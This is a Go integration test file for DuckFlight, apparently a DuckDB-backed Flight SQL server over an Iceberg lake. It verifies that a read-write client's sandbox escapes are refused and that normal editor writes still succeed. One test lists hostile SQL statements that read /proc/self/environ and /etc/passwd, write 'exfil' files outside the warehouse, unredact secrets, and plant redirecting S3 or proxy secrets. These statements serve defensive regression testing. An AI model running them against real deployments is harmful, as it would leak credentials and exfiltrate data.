//go:build duckdb_arrow

package duckflight_test

import (
	"context"
	"strings"

	"github.com/fairtier/duckflight/internal/config"
	"github.com/fairtier/duckflight/internal/engine"
)

// TestIcebergMain_EscapesClosed is the main, read-write instance against a
// real lake: a fully trusted read-write client (the SQL editor's credential)
// cannot read the server's credentials, reach a file or URL outside the
// warehouse, load an extension, attach something else, change a setting that
// would undo any of that, or plant a secret that redirects the server's own
// requests. Every statement below ran before DuckFlight 0.6.
func (s *IcebergSuite) TestIcebergMain_EscapesClosed() {
	ctx := context.Background()
	for _, q := range []string{"DROP TABLE IF EXISTS lake.default.locked_t", "CREATE TABLE lake.default.locked_t AS SELECT 1 AS i"} {
		_, err := s.client.ExecuteUpdate(ctx, q)
		s.Require().NoError(err, q)
	}

	for _, q := range []string{
		// The process's environment and the rest of /proc.
		"SELECT * FROM read_text('/proc/self/environ')",
		"SELECT * FROM read_blob('/proc/self/environ')",
		"SELECT * FROM read_text('/proc/1/environ')",
		"SELECT * FROM read_text('/proc/self/status')",
		"SELECT * FROM read_blob('/proc/self/mem')",
		"SELECT * FROM glob('/proc/self/*')",
		"SELECT * FROM glob('/**')",
		"SELECT * FROM read_csv('/etc/passwd')",
		// Writes outside the warehouse: local, another bucket, a URL.
		"COPY (SELECT 1 AS x) TO '/tmp/exfil.csv'",
		"COPY lake.default.locked_t TO 's3://some-other-bucket/exfil.parquet'",
		"COPY (SELECT 1 AS x) TO 'http://127.0.0.1:1/exfil.csv'",
		"EXPORT DATABASE '/tmp/exfil'",
		"SELECT * FROM read_parquet('s3://some-other-bucket/x.parquet')",
		"SELECT * FROM read_csv('http://127.0.0.1:1/x.csv')",
		// Extensions.
		"INSTALL spatial",
		"LOAD spatial",
		"FORCE INSTALL httpfs",
		// ATTACH of a path or another catalog.
		"ATTACH '/tmp/x.duckdb' AS x",
		"ATTACH 's3://some-other-bucket/x.duckdb' AS x",
		"ATTACH 'demo' AS other (TYPE iceberg, ENDPOINT 'http://127.0.0.1:1/catalog', AUTHORIZATION_TYPE 'none')",
		// The same catalog: an ATTACH that names no secret would use the
		// server's, and reach every warehouse its catalog client sees.
		"ATTACH '" + warehouseName + "' AS other (TYPE iceberg, ENDPOINT '" + s.lake.catalogURL + "')",
		"ATTACH 'another_warehouse' AS other (TYPE iceberg, ENDPOINT '" + s.lake.catalogURL + "', AUTHORIZATION_TYPE 'none')",
		// Replacing the lake, instance-wide, for every client.
		"DETACH lake",
		"USE memory.main; DETACH lake; ATTACH 'another_warehouse' AS lake (TYPE iceberg, ENDPOINT '" + s.lake.catalogURL + "')",
		"ATTACH ':memory:' AS scratch",
		// Settings that would undo the lockdown or redirect traffic.
		"SET enable_external_access = true",
		"SET allowed_directories = ['/']",
		"SET allowed_paths = ['/proc/self/environ']",
		"SET temp_directory = '/proc/self'",
		"SET http_proxy = '127.0.0.1:1'",
		"SET GLOBAL s3_endpoint = '127.0.0.1:1'",
		"SET lock_configuration = false",
		"RESET allowed_directories",
		"CALL enable_logging('HTTP')",
		// Secrets: neither read in clear nor planted.
		"SELECT * FROM duckdb_secrets(redact := false)",
		"CREATE SECRET proxy (TYPE http, HTTP_PROXY '127.0.0.1:1', SCOPE '" + s.lake.catalogURL + "')",
		"CREATE SECRET evil (TYPE s3, KEY_ID 'k', SECRET 's', ENDPOINT '127.0.0.1:1', SCOPE 's3://" + minioBucket + "/')",
		"CREATE OR REPLACE SECRET s3_secret (TYPE s3, KEY_ID 'k', SECRET 's', ENDPOINT '127.0.0.1:1')",
		"DROP SECRET s3_secret",
	} {
		_, err := s.query(s.client, q)
		s.Require().Error(err, q)
		s.NotContains(err.Error(), minioPassword, q)
		// Refused for the lockdown's reasons, not because the file, bucket
		// or host happens not to exist here.
		s.Truef(lockdownRefusal(err.Error()), "%q failed for another reason: %v", q, err)
	}

	// What is readable stays redacted, and DuckDB took no credential from
	// the environment into its settings.
	got, err := s.query(s.client, "SELECT string_agg(secret_string, '|') FROM duckdb_secrets()")
	s.Require().NoError(err)
	s.NotContains(got, minioPassword)
	s.Contains(got, "redacted")
	got, err = s.query(s.client, "SELECT coalesce(current_setting('s3_secret_access_key'), '')")
	s.Require().NoError(err)
	s.Empty(got)

	// The lake is untouched and still served, by fresh connections too.
	for range poolSize + 1 {
		got, err = s.query(s.client, "SELECT count(*) FROM lake.default.locked_t")
		s.Require().NoError(err)
		s.Equal("1", got)
	}
}

// TestIcebergMain_EditorWritesWork is what the lockdown must not take away:
// the SQL editor's writes to the workspace's lake, through the catalog, on
// connections booted before and after the lockdown.
func (s *IcebergSuite) TestIcebergMain_EditorWritesWork() {
	ctx := context.Background()
	for _, q := range []string{
		"DROP TABLE IF EXISTS lake.default.editor_t",
		"DROP TABLE IF EXISTS lake.default.editor_ctas",
		"CREATE SCHEMA IF NOT EXISTS lake.editor_ns",
		"CREATE TABLE lake.default.editor_t (id INTEGER, name VARCHAR)",
		"INSERT INTO lake.default.editor_t VALUES (1, 'a'), (2, 'b'), (3, 'c')",
		"UPDATE lake.default.editor_t SET name = 'B' WHERE id = 2",
		"DELETE FROM lake.default.editor_t WHERE id = 3",
		"CREATE TABLE lake.default.editor_ctas AS SELECT id * 10 AS id FROM lake.default.editor_t",
		"DROP TABLE IF EXISTS lake.editor_ns.t",
		"CREATE TABLE lake.editor_ns.t AS SELECT 1 AS i",
		"DROP TABLE lake.editor_ns.t",
		"CREATE TEMP TABLE editor_tmp AS SELECT 1 AS i",
		"CREATE TABLE memory.main.editor_scratch AS SELECT 1 AS i",
	} {
		_, err := s.client.ExecuteUpdate(ctx, q)
		s.Require().NoError(err, q)
	}

	tx, err := s.client.BeginTransaction(ctx)
	s.Require().NoError(err)
	_, err = tx.ExecuteUpdate(ctx, "INSERT INTO lake.default.editor_t VALUES (4, 'd')")
	s.Require().NoError(err)
	s.Require().NoError(tx.Commit(ctx))

	for q, want := range map[string]string{
		"SELECT string_agg(name, ',' ORDER BY id) FROM lake.default.editor_t": "a,B,d",
		"SELECT sum(id) FROM editor_ctas":                                     "30",
		"SELECT count(*) > 0 FROM iceberg_snapshots(lake.default.editor_t)":   "true",
	} {
		got, err := s.query(s.client, q)
		s.Require().NoError(err, q)
		s.Equal(want, got, q)
	}

	got, err := s.query(s.client, "SELECT count(*) FROM lake.default.editor_t")
	s.Require().NoError(err)
	s.Equal("3", got)

	// Residual, as on the read-only instance: inside allowed_directories
	// DuckDB permits raw reads and writes of the warehouse bucket. A
	// read-write member can change the lake anyway; what the lockdown takes
	// away is everything outside it.
	_, err = s.query(s.client, "SELECT count(*) FROM glob('s3://"+minioBucket+"/**')")
	s.Require().NoError(err)
	_, err = s.client.ExecuteUpdate(ctx, "COPY (SELECT 1 AS x) TO 's3://"+minioBucket+"/residual/x.parquet'")
	s.Require().NoError(err)
}

// lockdownRefusal reports whether a DuckDB or server error is one of the
// refusals the lockdown and the client statement policy produce.
func lockdownRefusal(msg string) bool {
	for _, reason := range []string{
		"disabled by configuration",                 // a file or URL outside allowed_directories
		"disabled through configuration",            // loading an extension
		"the configuration has been locked",         // any SET
		"Displaying unredacted secrets is disabled", // duckdb_secrets(redact := false)
		"managed by the server",                     // secret DDL (PermissionDenied)
	} {
		if strings.Contains(msg, reason) {
			return true
		}
	}
	return false
}

// TestIcebergMain_NoAllowlistFailsClosed: a main instance whose
// ALLOWED_DIRECTORIES was never set reaches the catalog and nothing else, so a
// table's data files are refused, not every bucket the storage key reaches,
// which was the default before 0.6.3.
func (s *IcebergSuite) TestIcebergMain_NoAllowlistFailsClosed() {
	ctx := context.Background()
	for _, q := range []string{"DROP TABLE IF EXISTS lake.default.closed_t", "CREATE TABLE lake.default.closed_t AS SELECT 1 AS i"} {
		_, err := s.client.ExecuteUpdate(ctx, q)
		s.Require().NoError(err, q)
	}

	eng, err := engine.NewEngine(&config.Config{
		MemoryLimit: "256MB", MaxThreads: 1, PoolSize: 1,
		IcebergEndpoint:  s.lake.catalogURL,
		IcebergWarehouse: warehouseName,
		S3Endpoint:       s.lake.s3Endpoint,
		S3DisableSSL:     true,
		S3AccessKey:      minioUser,
		S3SecretKey:      minioPassword,
		S3Region:         "local-01",
		S3URLStyle:       "path",
	})
	s.Require().NoError(err)
	defer func() { _ = eng.Close() }()
	ac, err := eng.Pool.Acquire(ctx)
	s.Require().NoError(err)
	defer eng.Pool.Discard(ac)

	// The catalog answers: the table is known.
	_, err = ac.ExecContext(ctx, "DESCRIBE lake.default.closed_t")
	s.Require().NoError(err)
	for _, q := range []string{
		"SELECT * FROM lake.default.closed_t",
		"INSERT INTO lake.default.closed_t VALUES (2)",
		"SELECT * FROM glob('s3://" + minioBucket + "/**')",
		"COPY (SELECT 1 AS x) TO 's3://" + minioBucket + "/closed/x.parquet'",
	} {
		_, err := ac.ExecContext(ctx, q)
		s.Require().Error(err, q)
		s.Contains(err.Error(), "disabled by configuration", q)
	}
}
